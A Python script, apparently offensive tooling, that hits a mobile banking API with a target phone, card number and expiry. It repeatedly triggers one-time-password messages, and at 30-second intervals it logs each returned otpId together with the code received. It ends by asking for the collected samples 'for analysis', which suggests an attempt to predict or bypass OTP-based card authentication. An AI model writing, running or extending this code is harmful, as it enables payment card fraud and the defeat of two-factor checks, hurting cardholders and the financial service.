import asyncio
import aiohttp
import json
import time
import sys
import os

# Add parent directory to path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from config import (
    MOBILE_API_URL, MOBILE_HEADERS, 
    OTP_TARGET_PHONE, OTP_TARGET_CARD, OTP_TARGET_EXPIRY,
    SSL_CTX
)
from utils import generate_mb_model, generate_stamp
from logger import log_info, log_error

class OTPSampler:
    def __init__(self):
        self.samples = []
        self.log_file = os.path.join(os.path.dirname(__file__), "logs", "otp_samples.json")
        os.makedirs(os.path.dirname(self.log_file), exist_ok=True)

    async def fetch_mb_model(self, session, headers):
        """Try to fetch a real mb_model from the server."""
        try:
            async with session.get(MOBILE_API_URL, headers=headers, ssl=SSL_CTX, timeout=10) as resp:
                text = await resp.text()
                data = json.loads(text)
                if data.get('result') == 0:
                    for inp in data.get('step', {}).get('inputs', []):
                        if inp.get('id') == 'mb_model':
                            return inp.get('value')
        except:
            pass
        return generate_mb_model()

    async def trigger_one(self, session, phone, card, expiry):
        """Trigger a single OTP and return the otpId."""
        headers = MOBILE_HEADERS.copy()
        headers['Spec-Revision'] = '29200428'
        
        mb_model = await self.fetch_mb_model(session, headers)
        
        payload = {
            "language": "en", "locale": "en", "timeZone": "GMT+02:00",
            "param.ext_phone": phone,
            "param.ext_cardNumber": card,
            "param.ext_cardExpiryDate": expiry,
            "param.mb_model": mb_model,
            "localeSource": "failed", "stamp": generate_stamp()
        }

        try:
            async with session.post(MOBILE_API_URL, data=payload, headers=headers, ssl=SSL_CTX, timeout=15) as resp:
                text = await resp.text()
                if resp.status == 200:
                    data = json.loads(text)
                    # Simple recursive find for int_otpId
                    def find_id(obj):
                        if isinstance(obj, dict):
                            if obj.get('id') == 'int_otpId': return obj.get('value')
                            for v in obj.values():
                                res = find_id(v)
                                if res: return res
                        elif isinstance(obj, list):
                            for i in obj:
                                res = find_id(i)
                                if res: return res
                        return None
                    
                    return find_id(data)
        except Exception as e:
            print(f"  [!] Trigger Error: {e}")
        return None

    def save_samples(self):
        with open(self.log_file, "w") as f:
            json.dump(self.samples, f, indent=4)
        print(f"\n  [+] Samples saved to {self.log_file}")

    async def run(self):
        print("\n========================================")
        print("   [+] OTP SAMPLER - DATA COLLECTION")
        print("========================================\n")
        
        phone = input(f" >> Target Phone [{OTP_TARGET_PHONE}]: ").strip() or OTP_TARGET_PHONE
        card = input(f" >> Target Card [{OTP_TARGET_CARD}]: ").strip() or OTP_TARGET_CARD
        expiry = input(f" >> Target Expiry [{OTP_TARGET_EXPIRY}]: ").strip() or OTP_TARGET_EXPIRY
        count = int(input(" >> How many samples to collect? [e.g. 5]: ").strip() or "5")
        delay = int(input(" >> Delay between requests (seconds)? [e.g. 30]: ").strip() or "30")

        async with aiohttp.ClientSession() as session:
            for i in range(count):
                print(f"\n  [#] Sample {i+1}/{count} | Time: {time.strftime('%H:%M:%S')}")
                otp_id = await self.trigger_one(session, phone, card, expiry)
                
                if otp_id:
                    print(f"  [+] Triggered! otpId: {otp_id}")
                    code = input("  [?] Enter the code you received (or skip with Enter): ").strip()
                    
                    sample = {
                        "timestamp": time.time(),
                        "time_str": time.strftime('%Y-%m-%d %H:%M:%S'),
                        "otp_id": otp_id,
                        "code": code
                    }
                    self.samples.append(sample)
                    self.save_samples()
                else:
                    print("  [!] Failed to trigger OTP. Check your internet or if you are blocked.")
                
                if i < count - 1:
                    print(f"  [i] Waiting {delay}s for next request...")
                    await asyncio.sleep(delay)

        print("\n  [!] Collection Finished.")
        print("  [!] Please send me the contents of 'logs/otp_samples.json' for analysis.")

if __name__ == "__main__":
    sampler = OTPSampler()
    try:
        asyncio.run(sampler.run())
    except KeyboardInterrupt:
        print("\n  [!] User interrupted collection.")
        sampler.save_samples()
